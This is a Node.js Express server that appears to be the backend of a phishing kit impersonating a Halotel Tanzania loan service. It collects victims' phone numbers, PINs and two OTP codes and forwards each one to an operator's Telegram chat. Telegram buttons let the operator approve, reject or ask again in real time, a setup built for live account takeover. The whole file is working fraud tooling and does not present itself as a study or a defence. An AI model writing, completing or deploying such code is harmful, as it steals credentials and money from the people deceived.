const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round((principal * r * f) / (f - 1));
  const totalRepayment = Math.round(monthlyInstallment * months);
  const interest = Math.max(0, totalRepayment - principal);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 CL 2 - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `🇹🇿 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

function buildLoginApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ LOGIN APPROVED",
    "",
    "🆕 NEW USER",
    `🇹🇿 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "✅ Status: Approved",
    "➡️ Next: First OTP (1/2)",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildLoginRejectedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ LOGIN REJECTED",
    "",
    "🆕 NEW USER",
    `🇹🇿 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "🚫 Status: Rejected / Invalid Credentials",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildFirstOtpMessage(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "1️⃣ HALOTEL TANZANIA - FIRST OTP (Step 1/2)",
    "",
    "🆕 NEW USER - FIRST VERIFICATION",
    `🇹🇿 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔐 First OTP Code: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Verify FIRST OTP:",
    "⏳ Timeout: 5 minutes",
    "📝 Next: Second OTP will be sent after approval"
  ].join("\n");
}

function buildSecondOtpMessage(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "2️⃣ HALOTEL TANZANIA - SECOND OTP (Step 2/2)",
    "",
    "🆕 NEW USER - SECOND VERIFICATION",
    `🇹🇿 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔐 Second OTP Code: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Verify SECOND OTP:",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

const firstOtpKeyboard = (refId) => [
  [
    { text: "✅ Correct", callback_data: `otp1_second:${refId}` },
    { text: "❌ Wrong Code", callback_data: `otp1_wrong:${refId}` },
    { text: "🔑 Wrong PIN", callback_data: `wrong_pin:${refId}` }
  ]
];

const secondOtpKeyboard = (refId) => [
  [
    { text: "✅ Correct", callback_data: `otp2_approve:${refId}` },
    { text: "❌ Wrong OTP", callback_data: `otp2_wrong:${refId}` }
  ]
];

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        if (action === "approve") rec.status = "OTP_1_REQUIRED";
        else if (action === "wrong_pin" || action === "invalid_creds") rec.status = "WRONG_PIN";
        else if (action === "otp1_wrong") rec.status = "OTP_1_WRONG";
        else if (action === "otp1_second") rec.status = "OTP_2_REQUIRED";
        else if (action === "otp1_approve" || action === "otp2_approve") rec.status = "COMPLETED";
        else if (action === "otp1_reject" || action === "otp2_reject") rec.status = "REJECTED";
        else if (action === "otp2_wrong") rec.status = "OTP_2_WRONG";

        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message && action === "approve") {
          await removeButtons(cb, buildLoginApprovedMessage(rec));
        } else if (cb.message && (action === "invalid_creds" || action === "wrong_pin")) {
          await removeButtons(cb, buildLoginRejectedMessage(rec));
        } else if (cb.message && action === "otp1_second") {
          await removeButtons(cb, `${cb.message.text}\n\n✅ First OTP Approved -> Waiting for Second OTP`);
        } else if (cb.message && action === "otp1_wrong") {
          await removeButtons(cb, `${cb.message.text}\n\n❌ Wrong Code -> Waiting for new First OTP`);
        } else if (cb.message && (action === "otp1_approve" || action === "otp2_approve")) {
          await removeButtons(cb, `${cb.message.text}\n\n✅ Approved`);
        } else if (cb.message && (action === "otp1_reject" || action === "otp2_reject")) {
          await removeButtons(cb, `${cb.message.text}\n\n🚫 Rejected`);
        } else if (cb.message && action === "otp2_wrong") {
          await removeButtons(cb, `${cb.message.text}\n\n❌ Wrong OTP -> Waiting for new Second OTP`);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months);
  if (Number.isNaN(principal) || principal < 50000 || principal > 2500000) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount." });
  }
  const calc = calcLoan(principal, months || 6);
  const referenceId = `HALO-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Tanzania"),
    countyCode: String(b.countyCode || "+255"),
    phoneNumber: String(b.phoneNumber || ""),
    loanPurpose: String(b.loanPurpose || "Personal"),
    monthlyIncome: Number(b.monthlyIncome || 0),
    pinCode: String(b.pinCode || ""),
    principal,
    months: months || 6,
    ...calc,
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), [
    [
      { text: "✅ Allow to proceed", callback_data: `approve:${referenceId}` },
      { text: "❌ Invalid credentials", callback_data: `invalid_creds:${referenceId}` }
    ]
  ]);

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/approve/${referenceId}`,
    devOtpCode: "1234"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Not found" });
  return res.json({ ok: true, referenceId: rec.referenceId, status: rec.status });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Not found");
  const map = {
    approve: "OTP_1_REQUIRED",
    wrong_pin: "WRONG_PIN",
    otp1_wrong: "OTP_1_WRONG",
    otp1_second: "OTP_2_REQUIRED",
    otp1_approve: "COMPLETED",
    otp1_reject: "REJECTED",
    otp2_approve: "COMPLETED",
    otp2_reject: "REJECTED",
    otp2_wrong: "OTP_2_WRONG"
  };
  if (map[req.params.action]) rec.status = map[req.params.action];
  return res.send(`Status: ${rec.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{4}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter a 4-digit OTP." });
  }
  rec.otp1 = String(otp).trim();
  rec.status = "OTP_1_PENDING_ADMIN";
  await notifyAdmin(buildFirstOtpMessage(rec, rec.otp1), firstOtpKeyboard(referenceId));
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp1WrongUrl: `/api/admin/action/otp1_wrong/${referenceId}`,
    devOtp1SecondUrl: `/api/admin/action/otp1_second/${referenceId}`,
    devOtp1ApproveUrl: `/api/admin/action/otp1_approve/${referenceId}`,
    devOtp1RejectUrl: `/api/admin/action/otp1_reject/${referenceId}`
  });
});

app.post("/api/verify-second-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{4}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter a 4-digit second OTP." });
  }
  rec.otp2 = String(otp).trim();
  rec.status = "OTP_2_PENDING_ADMIN";
  await notifyAdmin(buildSecondOtpMessage(rec, rec.otp2), secondOtpKeyboard(referenceId));
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp2ApproveUrl: `/api/admin/action/otp2_approve/${referenceId}`,
    devOtp2RejectUrl: `/api/admin/action/otp2_reject/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`Server running on ${PORT}`);
  pollTelegram();
});
      
